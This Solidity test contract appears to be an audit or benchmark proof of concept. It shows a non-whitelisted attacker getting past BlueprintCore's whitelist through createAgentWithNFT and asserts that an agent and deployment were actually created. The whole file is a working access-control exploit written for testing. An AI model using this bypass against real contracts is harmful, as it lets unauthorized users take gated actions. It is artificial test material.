// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "../src/BlueprintCore.sol";

contract Exploit_576_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // ---- setup by admin: register NFT contract used_576_L04_r2 for agent creation ----
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = makeAddr("attacker");

        // attacker is NOT whitelisted
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        // ---- attacker establishes prior project/deployment state (non-whitelisted) ----
        bytes32 priorProjectId = keccak256("prior-project");
        vm.startPrank(attacker);
        blueprint.createProjectIDAndDeploymentRequest(priorProjectId, "ipfs://prior", "https://attacker.example");
        vm.stopPrank();

        // ---- attack: non-whitelisted user creates an agent via createAgentWithNFT ----
        uint256 tokenId = 42;
        nft.mint(attacker, tokenId);

        bytes32 agentProjectId = keccak256("agent-project");
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (agentProjectId, "ipfs://agent", address(0), "https://attacker.example", tokenId)
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed: createAgentWithNFT reverted for non-whitelisted user");

        // ---- assert the forbidden effect: an agent/deployment was actually created ----
        (BlueprintCore.Status status,) =
            blueprint.requestDeploymentStatus(blueprint.getLatestDeploymentRequestID(attacker));
        assertTrue(status != BlueprintCore.Status.Init, "no deployment request created by attacker");
        assertEq(blueprint.getLatestUserProjectID(attacker), agentProjectId, "agent project not created");
        assertTrue(blueprint.nftTokenIdMap(tokenId) == BlueprintCore.Status.Pickup, "NFT not consumed");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");
    }
}
